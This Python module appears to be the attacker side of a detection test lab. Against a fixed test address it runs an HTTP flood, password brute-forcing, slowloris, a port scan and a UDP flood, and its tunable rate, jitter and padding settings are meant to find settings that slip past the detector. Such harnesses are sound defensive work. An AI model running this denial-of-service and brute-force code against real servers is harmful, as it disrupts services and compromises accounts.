"""The attacker. Runs inside the attacker namespace, and only against the test server.

    python3 -m sentry.attacks http-flood --seconds 10 --rate 300 --sources 4

Every attack has the same knobs, so that the attacker can look for settings that the detector
misses. The last line printed is a JSON object that says how much of the attack got through.
"""
import argparse
import asyncio
import json
import random
import time

SERVER = "10.3.0.1"        # fixed on purpose, so the script cannot be pointed at a real machine


class Attack:
    def __init__(self, a):
        self.a, self.rnd = a, random.Random(a.seed)
        self.start = time.time()
        self.end = self.start + a.seconds
        self.tried = self.done = 0
        self.per_second = [0] * (int(a.seconds) + 1)

    def got(self, success):
        """Counts one success, in total and for the second in which it happened."""
        self.done += bool(success)
        self.per_second[min(int(time.time() - self.start), len(self.per_second) - 1)] += bool(success)

    def source(self):
        return f"10.2.0.{(self.a.first_source - 1 + self.rnd.randrange(self.a.sources)) % 20 + 1}"

    async def connect(self, port, timeout=3):
        return await asyncio.wait_for(
            asyncio.open_connection(SERVER, port, local_addr=(self.source(), 0)), timeout)

    async def repeat(self, one):
        """Starts one() `rate` times a second, with the gaps varied by `jitter` (0 to 1)."""
        running = set()
        while time.time() < self.end:
            if len(running) < 2000:
                t = asyncio.create_task(one())
                running.add(t)
                t.add_done_callback(running.discard)
            gap = 1 / self.a.rate
            await asyncio.sleep(gap * self.rnd.uniform(1 - self.a.jitter, 1 + self.a.jitter))
        for t in running:
            t.cancel()

    async def http_flood(self):
        """Asks for the search page, which costs the server a database query, again and again."""
        async def one():
            try:
                r, w = await self.connect(80)
                for _ in range(self.a.per_connection):
                    self.tried += 1
                    pad = "x" * self.rnd.randint(self.a.padding // 2, self.a.padding)
                    w.write(f"GET /search HTTP/1.1\r\nHost: shop\r\nUser-Agent: {pad}\r\n\r\n".encode())
                    head = await asyncio.wait_for(r.readuntil(b"\r\n\r\n"), 3)
                    await asyncio.wait_for(r.readexactly(6000), 3)
                    self.got(b"200" in head)
                    if self.a.per_connection > 1:
                        await asyncio.sleep(self.rnd.uniform(0, 2 * self.a.think))
                w.close()
            except (OSError, TimeoutError, asyncio.IncompleteReadError):
                self.tried += 1
        await self.repeat(one)

    async def brute_force(self):
        """Tries passwords on the login service."""
        async def one():
            try:
                r, w = await self.connect(2222)
                await r.readline()
                for _ in range(min(3, self.a.per_connection)):
                    self.tried += 1
                    w.write(f"alice {self.rnd.getrandbits(48):x}{'x' * self.a.padding}\r\n".encode())
                    answer = await asyncio.wait_for(r.readline(), 3)
                    self.got(b"wrong" in answer)
                    await asyncio.sleep(self.rnd.uniform(0, 2 * self.a.think))
                w.close()
            except (OSError, TimeoutError):
                self.tried += 1
        await self.repeat(one)

    async def slowloris(self):
        """Opens web connections and never finishes the request, to occupy the server's slots."""
        async def one():
            self.tried += 1
            try:
                _, w = await self.connect(80)
                w.write(b"GET / HTTP/1.1\r\nHost: shop\r\n")
                sent = 0
                while time.time() < self.end:
                    await asyncio.sleep(self.rnd.uniform(1, 3))
                    w.write(b"X-%d: %d\r\n" % (sent, self.rnd.randint(1, 5000)))
                    await asyncio.wait_for(w.drain(), 3)
                    sent += 1
                    self.got(sent == 2)
            except (OSError, TimeoutError):
                pass
        await self.repeat(one)

    async def port_scan(self):
        """Tries one port after another to find the open ones."""
        ports = iter(self.rnd.sample(range(1, 20000), 19999))

        async def one():
            self.tried += 1
            try:
                _, w = await self.connect(next(ports))
                w.close()
                self.got(1)
            except ConnectionRefusedError:
                self.got(1)                     # a refusal also tells the scanner something
            except (OSError, TimeoutError):
                pass
        await self.repeat(one)

    async def udp_flood(self):
        async def one():
            self.tried += 1
            loop = asyncio.get_running_loop()
            got = loop.create_future()

            class P(asyncio.DatagramProtocol):
                def datagram_received(self, data, addr):
                    if not got.done():
                        got.set_result(1)
            t, _ = await loop.create_datagram_endpoint(
                P, local_addr=(self.source(), 0), remote_addr=(SERVER, 5353))
            for _ in range(self.a.per_connection):
                t.sendto(b"u" * (400 + self.a.padding))
            try:
                await asyncio.wait_for(got, 2)
                self.got(1)
            except TimeoutError:
                pass
            t.close()
        await self.repeat(one)


NAMES = {"http-flood": "http_flood", "brute-force": "brute_force", "slowloris": "slowloris",
         "port-scan": "port_scan", "udp-flood": "udp_flood"}


def main():
    p = argparse.ArgumentParser()
    p.add_argument("attack", choices=NAMES)
    p.add_argument("--seconds", type=float, default=10)
    p.add_argument("--rate", type=float, default=200, help="new connections per second")
    p.add_argument("--sources", type=int, default=4, help="how many attacker addresses to use, 1 to 20")
    p.add_argument("--first-source", type=int, default=1, help="number of the first address used")
    p.add_argument("--per-connection", type=int, default=1, help="requests on each connection")
    p.add_argument("--padding", type=int, default=20, help="extra bytes in each request")
    p.add_argument("--jitter", type=float, default=0.1, help="0 is a steady beat, 1 is irregular")
    p.add_argument("--think", type=float, default=0.0, help="average pause between requests, seconds")
    p.add_argument("--seed", type=int, default=1)
    a = p.parse_args()
    attack = Attack(a)
    asyncio.run(getattr(attack, NAMES[a.attack])())
    print(json.dumps({"tried": attack.tried, "done": attack.done,
                      "done_per_s": round(attack.done / a.seconds, 1), "per_second": attack.per_second}))


if __name__ == "__main__":
    main()
